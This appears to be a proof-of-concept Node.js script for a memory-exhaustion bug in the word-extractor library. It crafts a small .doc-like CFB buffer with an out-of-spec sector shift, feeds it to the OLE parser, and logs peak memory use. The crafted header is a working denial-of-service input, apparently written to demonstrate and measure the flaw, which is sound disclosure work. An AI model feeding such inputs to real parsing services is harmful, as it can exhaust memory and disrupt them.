// PoC: word-extractor trusts the CFB header sector shift. Builds a ~1 KB .doc-like
// buffer whose header declares sector shift N and SATSize=1, then measures memory.
const path = process.argv[2]; const shift = Number(process.argv[3] || 24);
const dir = require("path").dirname(path); const Ole = require(dir + "/word-ole-extractor.js"); const BufferReader = require(dir + "/buffer-reader.js"); const WordExtractor = class { extract(b) { return new Ole().extract(new BufferReader(b)); } };
const buf = Buffer.alloc(1024);
Buffer.from('D0CF11E0A1B11AE1', 'hex').copy(buf, 0);
buf.writeInt16LE(shift, 30);   // sector shift (spec: 9 or 12 only)
buf.writeInt16LE(6, 32);       // mini sector shift
buf.writeInt32LE(1, 44);       // SATSize = 1
buf.writeInt32LE(-2, 48);      // dir sec id
buf.writeInt32LE(4096, 56);
buf.writeInt32LE(-2, 60); buf.writeInt32LE(0, 64);
buf.writeInt32LE(-2, 68); buf.writeInt32LE(0, 72);
buf.writeInt32LE(0, 76);       // MSAT[0] = sector 0
for (let i = 1; i < 109; i++) buf.writeInt32LE(-1, 76 + i * 4);
const t0 = Date.now(); let peakExt = 0, peakHeap = 0;
const iv = setInterval(() => { const m = process.memoryUsage(); peakExt = Math.max(peakExt, m.external + m.arrayBuffers); peakHeap = Math.max(peakHeap, m.heapUsed); }, 5);
new WordExtractor().extract(buf).then(() => 'ok', (e) => 'err: ' + e.message.slice(0, 80)).then((r) => {
  clearInterval(iv); const m = process.memoryUsage();
  peakExt = Math.max(peakExt, m.external + m.arrayBuffers); peakHeap = Math.max(peakHeap, m.heapUsed);
  console.log(JSON.stringify({ inputBytes: buf.length, shift, result: r, ms: Date.now() - t0, peakExternalMB: Math.round(peakExt / 1048576), peakHeapMB: Math.round(peakHeap / 1048576), rssMB: Math.round(m.rss / 1048576) }));
});
